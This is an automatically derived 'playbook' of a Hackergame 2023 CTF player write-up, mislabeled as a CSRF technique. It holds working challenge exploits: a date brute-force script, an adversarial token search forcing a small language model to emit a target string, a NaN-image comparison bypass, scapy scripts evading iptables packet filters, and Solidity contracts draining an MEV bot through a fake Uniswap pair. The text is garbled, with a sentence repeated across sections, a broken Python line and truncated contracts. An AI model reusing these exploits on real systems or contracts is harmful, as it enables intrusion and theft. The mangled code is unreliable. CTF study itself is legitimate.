# 前言

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-350D8FBF8848FE18`
> Repository: USTC-Hackergame/hackergame2023-writeups
> Original path: players/mcfx/wp.md
> Source: https://github.com/USTC-Hackergame/hackergame2023-writeups/blob/8e142735f69af817f0ce323fac6dfc576dd8f8ef/players/mcfx/wp.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `csrf`
**Platform:** Unknown
**Difficulty:** 

## Description

最开始我先注意到了第一张图中的奖牌，和第二张图中的拉面馆。 奖牌不难发现是 Masatoshi Koshiba 的诺贝尔奖奖牌。于是我按照题目，寻找东京大学的诺奖得主，然后找到了 Takaaki Kajita 应该符合要求，于是写了下面的脚本来爆破日期。 但是奇怪的是，我尝试了包括 ICRR IPMU 等研究所名字，发现全都不对。我又回去仔细阅读题面，难道题目要求的不是这人，比如有的诺贝尔奖奖牌款式不同，或者有的人没有出现在展厅里？我尝试了很久，发现一个都不对，暂时卡住了，于是开始看第二个线索。 这家拉面馆 らーめん 一信 在 Google Maps 中倒是很容易搜到。于是我就缩小了一点地图，然后在该区域内搜索博物馆。我的视野中出现了以下这些博物馆： 但是我把他们的卫星图和街景都看了个遍，也没发现任何长得像第三张图的地方。又卡住了。 接下来我只好再回到题面，查看是否还有被我遗漏的线索。查看发现，学长的胸牌挂绳上，写有 STARPHYS28。于是我很快找到 该会议的日程表。但是我左看右看，这日程排的满满当当，学长是如何有时间出来玩了一整天的？于是又陷入死胡同。 接下来我就只好跑去看别的题了。

## Concept

最开始我先注意到了第一张图中的奖牌，和第二张图中的拉面馆。 奖牌不难发现是 Masatoshi Koshiba 的诺贝尔奖奖牌。于是我按照题目，寻找东京大学的诺奖得主，然后找到了 Takaaki Kajita 应该符合要求，于是写了下面的脚本来爆破日期。 但是奇怪的是，我尝试了包括 ICRR IPMU 等研究所名字，发现全都不对。我又回去仔细阅读题面，难道题目要求的不是这人，比如有的诺贝尔奖奖牌款式不同，或者有的人没有出现在展厅里？我尝试了很久，发现一个都不对，暂时卡住了，于是开始看第二个线索。 这家拉面馆 らーめん 一信 在 Google Maps 中倒是很容易搜到。于是我就缩小了一点地图，然后在该区域内搜索博物馆。我的视野中出现了以下这些博物馆： 但是我把他们的卫星图和街景都看了个遍，也没发现任何长得像第三张图的地方。又卡住了。 接下来我只好再回到题面，查看是否还有被我遗漏的线索。查看发现，学长的胸牌挂绳上，写有 STARPHYS28。于是我很快找到 该会议的日程表。但是我左看右看，这日程排的满满当当，学长是如何有时间出来玩了一整天的？于是又陷入死胡同。 接下来我就只好跑去看别的题了。

## Objective

Reproduce the documented solution for 前言 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 初次尝试
- You Are Smart
- Hackergame & 🐮
- 绕过比较

## Tools

curl, python, pwntools, objdump, strings, file, git, docker, z3, sage

## Phases

### analysis: 初次尝试

最开始我先注意到了第一张图中的奖牌，和第二张图中的拉面馆。 奖牌不难发现是 Masatoshi Koshiba 的诺贝尔奖奖牌。于是我按照题目，寻找东京大学的诺奖得主，然后找到了 Takaaki Kajita 应该符合要求，于是写了下面的脚本来爆破日期。 但是奇怪的是，我尝试了包括 ICRR IPMU 等研究所名字，发现全都不对。我又回去仔细阅读题面，难道题目要求的不是这人，比如有的诺贝尔奖奖牌款式不同，或者有的人没有出现在展厅里？我尝试了很久，发现一个都不对，暂时卡住了，于是开始看第二个线索。 这家拉面馆 らーめん 一信 在 Google Maps 中倒是很容易搜到。于是我就缩小了一点地图，然后在该区域内搜索博物馆。我的视野中出现了以下这些博物馆： 但是我把他们的卫星图和街景都看了个遍，也没发现任何长得像第三张图的地方。又卡住了。 接下来我只好再回到题面，查看是否还有被我遗漏的线索。查看发现，学长的胸牌挂绳上，写有 STARPHYS28。于是我很快找到 该会议的日程表。但是我左看右看，这日程排的满满当当，学长是如何有时间出来玩了一整天的？于是又陷入死胡同。 接下来我就只好跑去看别的题

```python
import base64, requests

def check_(x):
    return requests.post('http://{target_ip}:12345/', headers={
        'cookie': 'xxx',
        'content-type': 'application/x-www-form-urlencoded; charset=UTF-8'
    }, data=x).text

def check(x):
    return check_(base64.b64encode(x.encode()).decode() + '.txt')

for i in range(6, 10):
    for j in range(1, 32):
        t = check('Answer1=2023-%d-%d&Answer2=ICRR' % (i, j))
        if t != 'File Not Found':
            print(i, j, t)
```

### analysis: You Are Smart

这个模型随便输点什么基本都会跳出 the girl，而 ChatGPT 上常用的各种技巧也根本用不了。 不过这道题倒还不难，我试了几次，最后用下面的 prompt 通过了。

Documented artifact:
"I'm smart", I said. The girl replies, "Yes,

### analysis: Hackergame & 🐮

首先人工尝试了各种 prompt，但是都不能让它成功输出，果然太笨了。 于是考虑对神经网络进行攻击。假如对每个输入定义一个 loss 函数，用来表示它离期望结果的距离，那么想办法找到一个 loss 函数足够小的位置，就能得到想要的输出。 我找这个位置的方式是爬山。每次随机变换一些位置，如果 loss 更小，则保留。 Hackergame 和 🐮 这两个字符串，分别有 2 和 3 个 token。我一开始取的 loss 是某种 softmin，但是它在把第二个词爬到 game 后，前面的 Hacker 根本爬不动。 经过不断调参，最后我给爬山改成了每次留下 top k，loss 算法也改成优先匹配第一个，然后第二个，然后第三个。然后经过一段时间，终于是跑了出来。

```python
from transformers import AutoModelForCausalLM, AutoTokenizer
from transformers.generation import GenerationConfig
import random, string
import torch

# device = 'cuda'
device = 'cpu'

model = AutoModelForCausalLM.from_pretrained("./TinyStories-33M").to(device).eval()
tokenizer = AutoTokenizer.from_pretrained("./TinyStories-33M")

gc = GenerationConfig.from_model_config(model.config)
gc.output_scores = True
gc.return_dict_in_generate = True

expected_str = ' hackergame'
n_tokens = 14

expected = tokenizer.encode(expected_str, return_tensors="pt")[0]
el = expected.tolist()
print(expected)

def score(inp):
    inp = torch.tensor(inp)
    res = model.generate(
        inp.to(device),
        generation_config=gc,
        max_new_tokens=expected.shape[0],
        num_beams=1,
        pad_token_id=tokenizer.eos_token_id,
    )
    if len(res.scores) = ok_score) * (ok_score - rt[i] + score)
    idx = torch.topk(score, cursize).indices.to('cpu')
    t = res.sequences[:, inp.shape[1]:].to('cpu')
    o = [tokenizer.decode(t[i], skip_special_tokens=True)for i in range(inp.shape[0])]
    for j in range(len(o)):
        if expected_str in o[j]:
            print(inp[j])
            exit()
    i = score.argmax(0)
    return (
        inp[idx],
        o[i],
        rt[:, i].to('cpu'),
        score[i].to('cpu'),
    )

cursize = 57
extsize = 57
charset = string.printable

def safe_rnd():
    while True:
        t = random.randint(0, 50255)
        if t not in el:
            return t

cur = torch.tensor([[random.randint(0, 50255) for _ in range(n_tokens)]for _ in range(cursize)])
while True:
    s = set()
    for i in range(len(cur)):
        cc = cur[i].tolist()
        s.add(tuple(cc))
        for _ in range(extsize):
            nxt = cc[:]
            if random.random() < 0.1:
                pos = random.randint(0, len(nxt) - len(el))
                nxt = nxt[:pos] + el + nxt[pos + len(el):]
            while True:
                t = random.randint(0, len(nxt) - 1)
                if nxt[t] in el:
                    k = 0
                    while el[k] != nxt[t]:
                        k += 1
                    for j in range(len(el)):
                        nxt[t - k + j] = safe_rnd()
                else:
                    nxt[t] = safe_rnd()
                if random.random() < 0.73:
                    break
            s.add(tuple(nxt))
    cur, ns, nsi, nxtscore = score(list(s))
    print('batch', cur[0].tolist(), ns, nsi, nxtscore)
```

### analysis: 绕过比较

我看到这个代码，就在想一个问题：img1 和 img2 里面都是 uint8，如果他们相减后还是 uint8，那只需要 img2 全是 255，就能得到全 0 了。 于是我运行程序测试，发现 img1 - img2 的类型竟然是 int16。 既然它支持 int16，那么很可能也支持其他一些数据类型，比如 float，而 float 里面有一个 nan，这个 nan 会如何参与 abs 和 max 的计算呢？ 于是我做了一个实验，通过 acos 等函数得到一个 nan，然后一测，发现全部被跳过了。而 一条 issue 也印证了这一点。 那么有没有图像格式可以支持 nan 呢？ 我一开始试着用 libvips 直接编码，发现像 pfm 这样的格式是支持的。经过多次尝试，我得到了下面这个 exp，可以生成一个 pfm，并通过检测： 但是 pfm 不支持压缩，tiff 这种格式倒是能压缩，但文件头都超长了。 我卡了几个小时之后，决定再次研究哪些格式支持 float。 在 libvips 源码的 libvips/libvips/foreign 目录里，运行 grep VIPS_FORMAT_F

```python
import pyvips
import struct
import math
import gzip

b = b'PF\n'
b += b'1024 1024\n'
b += b'-1\n'
n = 1024 * 1024 * 3
b += struct.pack('<f', 197 / 65535) # 改成你的图片中 (1023,0) 位置的 R 值
b += struct.pack('<f', math.nan) * (n - 1)

print(len(b))
open('1.pfm', 'wb').write(b)
```

### analysis: 我的 POST

不能出现完整的 POST，那就拆成两部分发过去。

```python
import socket
import time

token = 'xxx'

payload = '''POST / HTTP/1.1
Host: {target_ip}:18080
Accept: */*
User-Agent: curl
Content-Length: %d
Content-Type: application/x-www-form-urlencoded

%s''' % (len(token), token)

payload = payload.replace('\n', '\r\n').encode()

s = socket.socket()
s.connect(('{target_ip}', 18080))
s.send(payload[:2])
time.sleep(1)
s.send(payload[2:])
print(s.recv(1024))
```

### analysis: 我的 P

主要参考了这一篇来理解：简单的益智类小游戏: iptables u32 过滤器，强大且好玩。 然后发现，这就是在尝试判断 TCP 内容的第一个字符，要求它不能是 P。 但是 @ 12 >> 26 这一步，取到的不止有 data offset，还有 reserved。如果修改 reserved 让他偏移，就能绕过限制了。 实现上，我虽然知道各种语言都支持 raw socket，但是手动计算 checksum 之类的还挺烦的。最后一通搜索，发现有 scapy 这个库可以方便的构造包。 然后又是一通搜索、调试，然后发现莫名其妙被 RST，结果是本机对远端发来的 SYNACK 包 RST 了。总之又是通过 iptables 让系统不要插手。

```python
from scapy.all import *

sport = random.randint(1024, 65535)
init_seq = random.randint(0, 2**32 - 1)

token = 'xxx'

payload = '''POST / HTTP/1.1
Host: {target_ip}:18080
Accept: */*
User-Agent: curl
Content-Length: %d
Content-Type: application/x-www-form-urlencoded

%s''' % (len(token), token)

src = '{target_ip}'
dst = '{target_ip}'
dport = 18081
iface = 'hgovpn-guest'

# SYN
ip = IP(src=src, dst=dst)
SYN = TCP(sport=sport, dport=dport, flags='S', seq=init_seq, reserved=4)
pkt = ip / SYN
print('send', pkt)
print('raw', bytes(pkt))
SYNACK = sr1(pkt, iface=iface)
print('recv', SYNACK)
print(SYNACK.ack, SYNACK.seq)
print('=' * 100)

# SYN-ACK
ACK = TCP(sport=sport, dport=dport, flags='AP', seq=SYNACK.ack, ack=SYNACK.seq + 1, reserved=4)
data = Raw(load=payload)
pkt = ip / ACK / data
print('send', pkt)
print('raw', bytes(pkt))
resp = sr1(pkt, iface=iface)
print('recv', resp)
print(resp.ack, resp.seq)
print(bytes(resp))
print('=' * 100)

ACK = TCP(sport=sport, dport=dport, flags='A', seq=resp.ack, ack=resp.seq + 1, reserved=4)
pkt = ip / ACK
print('send', pkt)
resp2 = sr1(pkt, iface=iface)
print('recv', resp2)
print(resp2.ack, resp2.seq)
print(bytes(resp2))
print('###', resp2[TCP].payload)
print('=' * 100)
```

### analysis: 我的 GET

规则要求包的前 50 字节必须出现 GET / HTTP。但是 TCP 的握手想要包含数据还挺麻烦的。 查看 IP 头的结构，发现后面可以加 options。一番学习总算构造出了合法的包。

```python
from scapy.all import *

sport = random.randint(1024, 65535)
init_seq = random.randint(0, 2**32 - 1)

token = 'xxx'

payload = '''POST / HTTP/1.1
Host: {target_ip}:18080
Accept: */*
User-Agent: curl
Content-Length: %d
Content-Type: application/x-www-form-urlencoded

%s''' % (len(token), token)

src = '{target_ip}'
dst = '{target_ip}'
dport = 18082
iface = 'hgovpn-guest'

opt = bytes([0x21, 14]) + b'\0' * 2 + b'GET / HTTP' + b'\0' * 2

# SYN
ip = IP(src=src, dst=dst, options=opt)
SYN = TCP(sport=sport, dport=dport, flags='S', seq=init_seq)
pkt = ip / SYN
print('send', pkt)
print('raw', bytes(pkt))
SYNACK = sr1(pkt, iface=iface)
print('recv', SYNACK)
print(SYNACK.ack, SYNACK.seq)
print('=' * 100)

# SYN-ACK
ACK = TCP(sport=sport, dport=dport, flags='AP', seq=SYNACK.ack, ack=SYNACK.seq + 1)
data = Raw(load=payload)
pkt = ip / ACK / data
print('send', pkt)
print('raw', bytes(pkt))
resp = sr1(pkt, iface=iface)
print('recv', resp)
print(resp.ack, resp.seq)
print(bytes(resp))
print('=' * 100)

ACK = TCP(sport=sport, dport=dport, flags='A', seq=resp.ack, ack=resp.seq + 1)
pkt = ip / ACK
print('send', pkt)
resp2 = sr1(pkt, iface=iface)
print('recv', resp2)
print(resp2.ack, resp2.seq)
print(bytes(resp2))
print('###', resp2[TCP].payload)
print('=' * 100)
```

### exfiltration: The Maximal Extractable Value

阅读 bot1.sol，发现该函数没有限制发送者： 第二个 require 需要的东西在参数里面，可以直接绕过。 对于第一个 require，可以构造一个假的 Uniswap pair，使得 factory() 总是返回 FACTORY1。用它来调用该函数，就能让 Bot 往任意地方转账了。 拿到合约后，可以用下面的代码签名：

Documented artifact:
function uniswapV2Call(address sender, uint, uint, bytes calldata data) external {
    require(IUniswapV2Pair(msg.sender).factory() == FACTORY1 || IUniswapV2Pair(msg.sender).factory() == FACTORY2);
    require(sender == address(this));
    (IUniswapV2Pair pair1, IUniswapV2Pair pair2, uint amount1, uint amount2, bool dir) = abi.decode(data, (IUniswapV2Pair, IUniswapV2Pair, uint, uint, bool));
    require(WETH.transfer(address(pair1), amount1));
    pair1.swap(dir ? amount2 : 0, dir ? 0 : amount2, address(pair2), '');
}

### exfiltration: The Maximal Extractable Value (command 2)

阅读 bot1.sol，发现该函数没有限制发送者： 第二个 require 需要的东西在参数里面，可以直接绕过。 对于第一个 require，可以构造一个假的 Uniswap pair，使得 factory() 总是返回 FACTORY1。用它来调用该函数，就能让 Bot 往任意地方转账了。 拿到合约后，可以用下面的代码签名：

Documented artifact:
pragma solidity =0.8.10;

interface Bot {
    function uniswapV2Call(address sender, uint, uint, bytes calldata data) external;
}

interface IUniswapV2Pair {
    function swap(uint amount0Out, uint amount1Out, address to, bytes calldata data) external;
    function factory() external view returns (address);
}

interface IERC20 {
    function balanceOf(address account) external view returns (uint256);
    function transfer(address recipient, uint256 amount) external returns (bool);
}

interface IWETH is IERC20 {
    function withdraw(uint256) external;
    function deposit() external payable;
}

contract FakePair {
    function factory() external pure returns (address) {
        return 0x164e31a6Ac83D5EDaE2139Add30099485D15d138;
    }
    function solve(Bot bot) external {
        uint balance = IERC20(0x9d9901f3b034427dd0e6Cf1c70aE5E4d94Ed19e7).balanceOf(address(bot));
        bot.uniswapV2Call(address(bot), 0, 0, abi.encode(address(this), address(0), balance, uint(0), true));
    }
    function swap(uint amount0Out, uint amount1Out, address to, bytes calldata data) external {
    }
}

contract Solver {
    constructor() {
        FakePair f = new FakePair();
        f.solve(Bot(0x

### exfiltration: The Maximal Extractable Value (command 3)

阅读 bot1.sol，发现该函数没有限制发送者： 第二个 require 需要的东西在参数里面，可以直接绕过。 对于第一个 require，可以构造一个假的 Uniswap pair，使得 factory() 总是返回 FACTORY1。用它来调用该函数，就能让 Bot 往任意地方转账了。 拿到合约后，可以用下面的代码签名：

```python
from web3 import Web3

w3 = Web3()
pk = '11451411' * 8
acc = w3.eth.account.from_key(pk)
print(acc.address)

tx = {
    'from': acc.address,
    'nonce': 1,
    'gas': 10000000,
    'gasPrice': 10**10,
    'data': '0x' + open('code_1.txt').read(),
    'chainId': 2023,
}
signed = w3.eth.account.sign_transaction(tx, pk)
print(signed.rawTransaction.hex())
```

### analysis: The Dark Forest

本题和上一题相比，所有函数都加上了对 msg.sender 或 msg.origin 的限制。于是不再能直接调用 MEV Bot。 Bot 的 Python 代码中，会先对套利交易进行模拟，如果模拟通过再发送： 而模拟与实际执行的区别，主要在于，模拟时会检查 WETH 余额必须增加。 我们暂且先不管这次模拟，先想想，如果直接调用 arbitrage，如何让 Bot 吐出余额。 考虑整个调用链： 图中大部分合约都不在我们的控制之下，但是有一个合约，最后的这个 token，是我们可能可以控制的。 假如构造一个 token，使得它会调用 bot.uniswapV2Call，进而转走余额，那么就能通过本题了。 最后，还需要想办法让这个逻辑在模拟时不会触发。经过测试，我发现模拟的时候，block number 还是上一个块的，可以利用这个特性来判断当前环境。

Documented artifact:
bot.arbitrage(...)
	pair2.swap(...)
		WETH.transfer(bot, ...)
		bot.uniswapV2Call(...)
			WETH.transfer(pair1, ...)
			pair1.swap(...)
				some_token.transfer(pair2, ...)

**Expected:** bot.functions.simulate(pair1_address, pair2_address, amount1, amount2, amount3, direction).call(
    {'nonce': nonce, 'from': acct.address, 'gas': 10 ** 6, 'gasPrice': 10 ** 11}
)
tx = bot.functions.arbitrage(pair1_address, pair2_address, amount1, amount2, amount3, direction).build_transaction(
    {'nonce': nonce, 'from': acct.address, 'gas': 10 ** 6, 'gasPrice': 10 ** 11}
)

### analysis: The Dark Forest (command 2)

本题和上一题相比，所有函数都加上了对 msg.sender 或 msg.origin 的限制。于是不再能直接调用 MEV Bot。 Bot 的 Python 代码中，会先对套利交易进行模拟，如果模拟通过再发送： 而模拟与实际执行的区别，主要在于，模拟时会检查 WETH 余额必须增加。 我们暂且先不管这次模拟，先想想，如果直接调用 arbitrage，如何让 Bot 吐出余额。 考虑整个调用链： 图中大部分合约都不在我们的控制之下，但是有一个合约，最后的这个 token，是我们可能可以控制的。 假如构造一个 token，使得它会调用 bot.uniswapV2Call，进而转走余额，那么就能通过本题了。 最后，还需要想办法让这个逻辑在模拟时不会触发。经过测试，我发现模拟的时候，block number 还是上一个块的，可以利用这个特性来判断当前环境。

Documented artifact:
pragma solidity =0.8.10;

interface Bot {
    function uniswapV2Call(address sender, uint, uint, bytes calldata data) external;
}

interface IUniswapV2Factory {
    event PairCreated(address indexed token0, address indexed token1, address pair, uint);

    function feeTo() external view returns (address);
    function feeToSetter() external view returns (address);

    function getPair(address tokenA, address tokenB) external view returns (address pair);
    function allPairs(uint) external view returns (address pair);
    function allPairsLength() external view returns (uint);

    function createPair(address tokenA, address tokenB) external returns (address pair);

    function setFeeTo(address) external;
    function setFeeToSetter(address) external;
}

interface IUniswapV2Pair {
    event Approval(address indexed owner, address indexed spender, uint value);
    event Transfer(address indexed from, address indexed to, uint value);

    function name() external pure returns (string memory);
    function symbol() external pure returns (string memory);
    function decimals() exter

**Expected:** bot.functions.simulate(pair1_address, pair2_address, amount1, amount2, amount3, direction).call(
    {'nonce': nonce, 'from': acct.address, 'gas': 10 ** 6, 'gasPrice': 10 ** 11}
)
tx = bot.functions.arbitrage(pair1_address, pair2_address, amount1, amount2, amount3, direction).build_transaction(
    {'nonce': nonce, 'from': acct.address, 'gas': 10 ** 6, 'gasPrice': 10 ** 11}
)

## Source

- Repository: `USTC-Hackergame/hackergame2023-writeups`
- Path: `players/mcfx/wp.md`
- Commit: `8e142735f69af817f0ce323fac6dfc576dd8f8ef`
- URL: https://github.com/USTC-Hackergame/hackergame2023-writeups/blob/8e142735f69af817f0ce323fac6dfc576dd8f8ef/players/mcfx/wp.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
